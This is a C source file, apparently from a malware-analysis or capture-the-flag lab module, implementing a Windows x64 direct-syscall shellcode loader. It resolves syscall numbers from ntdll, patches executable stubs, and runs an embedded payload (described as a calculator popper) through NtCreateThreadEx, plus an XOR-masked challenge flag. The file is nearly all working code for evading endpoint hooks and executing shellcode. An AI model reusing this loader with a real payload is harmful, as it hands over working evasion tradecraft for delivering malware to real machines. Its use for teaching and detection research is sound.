/* ===========================================================================
 * loader.c - DIRECT-syscall shellcode loader (x64, Windows)
 * ---------------------------------------------------------------------------
 * Module 4 / Challenge C2 - "Direct & Off By One"
 *
 * Execution path:
 *   1. VirtualAlloc a private RW region, copy the read-only stub templates
 *      out of .text into it.
 *   2. Resolve each gate's SSN out of ntdll, patch it into the COPY at +4.
 *   3. Flip the stub copy to RX.
 *   4. Call through the patched copies:
 *        NtAllocateVirtualMemory → landing zone
 *        copy payload
 *        NtProtectVirtualMemory → RX
 *        NtCreateThreadEx → execute
 *        NtWaitForSingleObject, NtClose
 *
 * BENIGN BY CONSTRUCTION: the embedded payload is 276 bytes whose only effect
 * on this lab build is to pop the Windows calculator. It carries no C2 and no
 * persistence. See ../../Assets/Docs/BENIGN_PAYLOAD.md.
 *
 * Lab use only: CADMUS-MARE07 detonation host (wvvm). Snapshot first.
 * ======================================================================== */
#include <windows.h>
#include <winternl.h>
#include <stdio.h>
#include "hellsgate.h"
#include "payload.h"

/* ===========================================================================
 * Flag plumbing (Module 4 challenge harness)
 * ---------------------------------------------------------------------------
 * The flag is NOT stored in plaintext. `flag_blob` is XOR-masked at build time
 * and must be unmasked with FLAG_KEY before it means anything, so `strings`
 * will not find it. The unmasking path is only reachable when the sample is
 * run with the magic marker argument, which keeps the compiler from proving
 * the code dead while still leaving it visible to the analyst.
 * ======================================================================== */
#include "flag_blob.h"

static volatile unsigned long long g_build_anchor = (unsigned long long)FLAG_ANCHOR;

static NOINLINE void materialise_flag(char *out, const unsigned char *blob, unsigned n)
{
    for (unsigned i = 0; i < n; i++)
        out[i] = (char)(blob[i] ^ (unsigned char)((FLAG_KEY >> (8 * (i % 8))) & 0xFF));
}

/* Called from main() only when argv[1] is the marker. Returns 0 always. */
static void reveal_if_asked(int argc, char **argv)
{
    if (argc < 2 || argv[1][0] != 'z' || argv[1][1] != 'z') return;
    char buf[FLAG_LEN + 1];
    materialise_flag(buf, flag_blob, FLAG_LEN);
    buf[FLAG_LEN] = 0;
    (void)g_build_anchor;      /* keep the anchor live across the call */
    printf("%s\n", buf);
}

/* ---- stub templates, emitted contiguously by syscall_stubs.asm ---------- */
extern BYTE StubBlockStart[];
extern BYTE StubBlockEnd[];

#define STUB_COUNT  5
static const int STUB_SIZE = 11;   /* mov r10,rcx | mov eax,imm32 | syscall | ret */

/* ---- raw NT prototypes: called through pointers, never by symbol --------- */
typedef NTSTATUS (NTAPI *pNtAllocateVirtualMemory)(HANDLE, PVOID *, ULONG_PTR, PSIZE_T, ULONG, ULONG);
typedef NTSTATUS (NTAPI *pNtProtectVirtualMemory)(HANDLE, PVOID *, PSIZE_T, ULONG, PULONG);
typedef NTSTATUS (NTAPI *pNtCreateThreadEx)(PHANDLE, ACCESS_MASK, PVOID, HANDLE, PVOID, PVOID, ULONG, SIZE_T, SIZE_T, SIZE_T, PVOID);
typedef NTSTATUS (NTAPI *pNtWaitForSingleObject)(HANDLE, BOOLEAN, PLARGE_INTEGER);
typedef NTSTATUS (NTAPI *pNtClose)(HANDLE);

/* ---- memory constants (raw values, no header dependency) ---------------- */
#define MEM_COMMIT_RESERVE_  0x3000u
#define PAGE_READWRITE_      0x04u
#define PAGE_EXECUTE_READ_   0x20u
#define THREAD_ALL_ACCESS_   0x1FFFFFu

int main(int argc, char **argv)
{
    reveal_if_asked(argc, argv);
    printf("[*] payload: %u bytes\n", (unsigned)PAYLOAD_LEN);

    /* ---- 1. private RW copy of the stub templates ---------------------- */
    const SIZE_T block_len = (SIZE_T)(StubBlockEnd - StubBlockStart);
    if (block_len != (SIZE_T)(STUB_COUNT * STUB_SIZE)) {
        printf("[-] stub block is %zu bytes, expected %d\n",
               (size_t)block_len, STUB_COUNT * STUB_SIZE);
        return 1;
    }

    BYTE *stubs = (BYTE *)VirtualAlloc(NULL, block_len,
                                       MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!stubs) { printf("[-] VirtualAlloc for stubs failed\n"); return 1; }
    memcpy(stubs, StubBlockStart, block_len);
    printf("[+] stub copy @ %p (%zu bytes, RW)\n", (void *)stubs, (size_t)block_len);

    /* ---- 2. resolve + patch the copy ----------------------------------- */
    static const char *names[STUB_COUNT] = {
        "NtAllocateVirtualMemory",
        "NtProtectVirtualMemory",
        "NtCreateThreadEx",
        "NtWaitForSingleObject",
        "NtClose",
    };

    for (int i = 0; i < STUB_COUNT; i++) {
        int ssn = resolve_ssn(names[i]);
        if (ssn < 0) {
            printf("[-] %s: SSN not resolved (hooked or missing)\n", names[i]);
            fflush(stdout);
            return 1;
        }
        if (!patch_stub(stubs + (i * STUB_SIZE), ssn)) {
            printf("[-] %s: patch failed\n", names[i]);
            return 1;
        }
        printf("[+] %-32s SSN=0x%03X\n", names[i], ssn);
    }

    /* ---- 3. flip the stub copy to RX before executing it --------------- */
    DWORD oldp = 0;
    if (!VirtualProtect(stubs, block_len, PAGE_EXECUTE_READ, &oldp)) {
        printf("[-] VirtualProtect(stubs) failed: %lu\n", GetLastError());
        return 1;
    }
    printf("[+] stub copy RX\n");

#define STUB(i) ((BYTE *)stubs + ((i) * STUB_SIZE))
    pNtAllocateVirtualMemory   NtAlloc        = (pNtAllocateVirtualMemory)(void *)STUB(0);
    pNtProtectVirtualMemory    NtProtect      = (pNtProtectVirtualMemory)(void *)STUB(1);
    pNtCreateThreadEx          NtCreateThread = (pNtCreateThreadEx)(void *)STUB(2);
    pNtWaitForSingleObject     NtWait         = (pNtWaitForSingleObject)(void *)STUB(3);
    pNtClose                   NtCloseFn      = (pNtClose)(void *)STUB(4);

    /* ---- 4. allocate, copy, protect, execute --------------------------- */
    PVOID  base = NULL;
    SIZE_T size = PAYLOAD_LEN;
    NTSTATUS st = NtAlloc((HANDLE)-1, &base, 0, &size,
                          MEM_COMMIT_RESERVE_, PAGE_READWRITE_);
    if (st < 0 || !base) {
        printf("[-] NtAllocateVirtualMemory: 0x%08lX\n", (unsigned long)st);
        return 1;
    }
    printf("[+] RW region @ %p (%zu bytes)\n", base, (size_t)size);

    for (SIZE_T i = 0; i < PAYLOAD_LEN; i++)
        ((PBYTE)base)[i] = payload[i];

    PVOID  prot_addr = base;
    SIZE_T prot_len  = PAYLOAD_LEN;
    ULONG  old_prot  = 0;
    st = NtProtect((HANDLE)-1, &prot_addr, &prot_len, PAGE_EXECUTE_READ_, &old_prot);
    if (st < 0) {
        printf("[-] NtProtectVirtualMemory: 0x%08lX\n", (unsigned long)st);
        return 1;
    }
    printf("[+] RX region @ %p (old prot 0x%lX)\n", base, (unsigned long)old_prot);

    HANDLE hThread = NULL;
    st = NtCreateThread(&hThread, THREAD_ALL_ACCESS_, NULL, (HANDLE)-1,
                        base, NULL, 0, 0, 0, 0, NULL);
    if (st < 0 || !hThread) {
        printf("[-] NtCreateThreadEx: 0x%08lX\n", (unsigned long)st);
        return 1;
    }
    printf("[+] thread %p created\n", hThread);

    NtWait(hThread, FALSE, NULL);
    NtCloseFn(hThread);
    printf("[+] done\n");
    return 0;
}
